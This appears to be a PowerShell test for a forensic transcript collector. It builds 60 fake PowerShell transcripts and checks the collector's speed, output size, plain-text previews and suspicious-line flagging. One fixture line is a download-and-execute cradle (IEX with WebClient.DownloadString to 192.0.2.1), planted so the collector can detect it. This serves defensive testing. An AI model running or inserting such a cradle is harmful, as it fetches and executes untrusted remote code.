<#
.SYNOPSIS
    Collectors that save lines of a text file must save plain text.

.DESCRIPTION
    A line from Get-Content carries its drive and provider with it, and ConvertTo-Json writes all of that
    out. In the lab, 292 PowerShell transcripts ran for 22 minutes and then failed with nothing saved.
    This test gives the transcript collector 60 transcripts and checks the time, size and text it saves.
#>
$ErrorActionPreference = 'Continue'; $fail = 0
function Check($name, [bool]$ok, $detail = '') {
    if ($ok) { Write-Host "  [PASS] $name" -ForegroundColor Green } else { Write-Host "  [FAIL] $name $detail" -ForegroundColor Red; $script:fail++ }
}
$root = (Resolve-Path (Join-Path $PSScriptRoot '..')).Path
$out = Join-Path ([IO.Path]::GetTempPath()) "hawktext$PID"; $in = Join-Path "$env:LOCALAPPDATA\Temp" "hawktext-in$PID"
try {
    [void](New-Item -ItemType Directory -Force $out, $in)
    $text = @('**********************', 'Windows PowerShell transcript start', 'Start time: 20261229120000', 'Username: LAB\user', 'Machine: LAB-PC (Microsoft Windows NT 10.0)') + (1..40 | ForEach-Object { "PS C:\> Get-Item $_" })
    foreach ($i in 1..60) { [IO.File]::WriteAllLines("$in\PowerShell_transcript.LAB.$i.txt", $text) }
    [IO.File]::AppendAllText("$in\PowerShell_transcript.LAB.7.txt", "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')")
    $env:DFIR_OUTPUT = $out; $env:DFIR_CASE = 'TEXT'; $clock = [Diagnostics.Stopwatch]::StartNew()
    $p = Start-Process powershell.exe "-NoProfile -ExecutionPolicy Bypass -File `"$root\Scripts\Execution\PS_Transcript_Collection.ps1`"" -PassThru -WindowStyle Hidden
    [void]$p.Handle; $done = $p.WaitForExit(120000); if (-not $done) { $p.Kill() }
    Check 'transcript collector finishes within two minutes' $done
    $f = Get-ChildItem $out -Filter 'PS_Transcripts_*.json' | Where-Object Name -notlike '*.hash.json' | Select-Object -First 1
    Check 'transcript evidence saved' ($f -and $f.Length -gt 0)
    if ($f -and $f.Length) {
        $d = Get-Content -LiteralPath $f.FullName -Raw | ConvertFrom-Json
        $mine = @($d.AllTranscripts | Where-Object { $_.FullPath -like "*hawktext-in$PID*" })
        Check 'all 60 transcripts listed' ($mine.Count -eq 60) "($($mine.Count))"
        Check 'preview is plain text' ($mine.Count -and @($mine[0].Preview)[1] -ceq 'Windows PowerShell transcript start')
        Check 'user, computer and line count kept' ($mine[0].UserName -eq 'LAB\user' -and $mine[0].MachineName -like 'LAB-PC*' -and $mine[0].LineCount -ge 45)
        Check 'only the download is suspicious' (@($mine | Where-Object IsSuspicious).Count -eq 1)
        $per = $f.Length / [Math]::Max(1, $d.TranscriptCount); Check 'under 20 KB for each transcript' ($per -lt 20KB) "($([int]$per) bytes)"
    }
    Write-Host ("  {0:N1} seconds" -f $clock.Elapsed.TotalSeconds)
} catch {
    # A crash is a failure too. Without this the summary below would say that all is well.
    $fail++; Write-Host "  [FAIL] the test itself stopped: $_ ($($_.InvocationInfo.ScriptLineNumber))" -ForegroundColor Red
} finally { foreach ($x in $out, $in) { if ($x -like '*hawktext*') { Remove-Item -LiteralPath $x -Recurse -Force -ErrorAction SilentlyContinue } } }
# Any collector that keeps whole lines from Get-Content in its evidence has the same fault
$bad = foreach ($s in Get-ChildItem "$root\Scripts" -Recurse -Filter *.ps1) {
    foreach ($m in [regex]::Matches([IO.File]::ReadAllText($s.FullName), '(?m)^\s*\$(\w+)\s*=\s*@?\(?Get-Content (?!.*(-Raw|ToString\(\)|ConvertFrom-Json)).*$')) {
        $v = $m.Groups[1].Value; if ([IO.File]::ReadAllText($s.FullName) -match "(?m)^\s*(Commands|Preview|Content|Lines|History)\s*=\s*@?\(?\`$$v\)?\s*$") { "$($s.Name): $v" }
    }
}
Check 'no collector saves raw Get-Content lines' (-not $bad) ($bad -join ', ')
exit $fail
